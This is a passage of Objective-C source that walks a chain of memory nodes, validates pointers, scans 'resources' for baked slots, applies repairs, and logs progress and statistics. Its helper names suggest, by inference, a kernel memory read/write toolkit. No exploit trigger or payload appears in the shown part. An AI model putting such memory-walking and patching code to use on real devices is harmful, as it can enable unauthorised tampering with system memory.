                    tag, (unsigned long)nodeCount,
                    (unsigned long long)slot, KRWHex64(handle),
                    KRWHex64(resource), resOff]];
            }
            if (resource) {
                resCount += 1;
                resOffHit[resOff == 0x08 ? 0 : resOff == 0x10 ? 1 :
                         resOff == 0x20 ? 2 : resOff == 0x28 ? 3 : 5] += 1;
                RouteBRepairStats st;
                memset(&st, 0, sizeof(st));
                [self routeBScanResource:resource tag:tag
                             startTicks:passStart
                            deadlineMs:(NSUInteger)
                                (kRouteBPassBudgetSeconds * 1000.0)
                                  stats:&st];
                bandHits += st.bandHits;
                repairs += st.repairs;
                if (!firstBaked && st.firstBaked) {
                    firstBaked = st.firstBaked;
                    firstBakedOff = st.firstBakedOff;
                }
            }
            // Collision chain (if any) -- re-gated (Law 2/4/5).
            node = level == 0 ? [self routeBReadStrip:node + 0x00] : 0;
            if (node && !RouteBPointerPlausible(node)) node = 0;
        }
        if (nodeCount >= kRouteBMaxNodes) break;
        if (BulkElapsedMilliseconds(passStart) >
            (NSUInteger)(kRouteBPassBudgetSeconds * 1000.0)) {
            [self emit:[NSString stringWithFormat:
                @"ROUTE-B %@ budget exhausted at node#%lu", tag,
                (unsigned long)nodeCount]];
            break;
        }
        if ((nodeCount & 63) == 0 && nodeCount) {
            [self routeBCrumb:[NSString stringWithFormat:
                @"ROUTE-B %@ progress nodes=%lu res=%lu band=%lu rep=%lu "
                "bails=%lu", tag, (unsigned long)nodeCount,
                (unsigned long)resCount, (unsigned long)bandHits,
                (unsigned long)repairs, (unsigned long)nodeBails]];
        }
    }
    // beta84: chased resources (window-chase vtable hits) get the same
    // baked-slot scan + repair even when no container was found.
    for (NSNumber *rn in chaseResources) {
        RouteBRepairStats st;
        memset(&st, 0, sizeof(st));
        [self routeBScanResource:rn.unsignedLongLongValue tag:tag
                     startTicks:passStart
                    deadlineMs:(NSUInteger)(kRouteBPassBudgetSeconds * 1000.0)
                          stats:&st];
        resCount += 1;
        bandHits += st.bandHits;
        repairs += st.repairs;
        if (!firstBaked && st.firstBaked) {
            firstBaked = st.firstBaked;
            firstBakedOff = st.firstBakedOff;
        }
    }
    [self routeBCrumb:[NSString stringWithFormat:
        @"ROUTE-B %@ DONE nodes=%lu res=%lu band=%lu repairs=%lu "
        "resOff={08:%lu,10:%lu,20:%lu,28:%lu,other:%lu} firstBaked=%@ "
        "firstBakedOff=0x%02zx",
        tag, (unsigned long)nodeCount, (unsigned long)resCount,
        (unsigned long)bandHits, (unsigned long)repairs,
        (unsigned long)resOffHit[0], (unsigned long)resOffHit[1],
        (unsigned long)resOffHit[2], (unsigned long)resOffHit[3],
        (unsigned long)resOffHit[5], KRWHex64(firstBaked),
        (unsigned long)firstBakedOff]];
}

@end
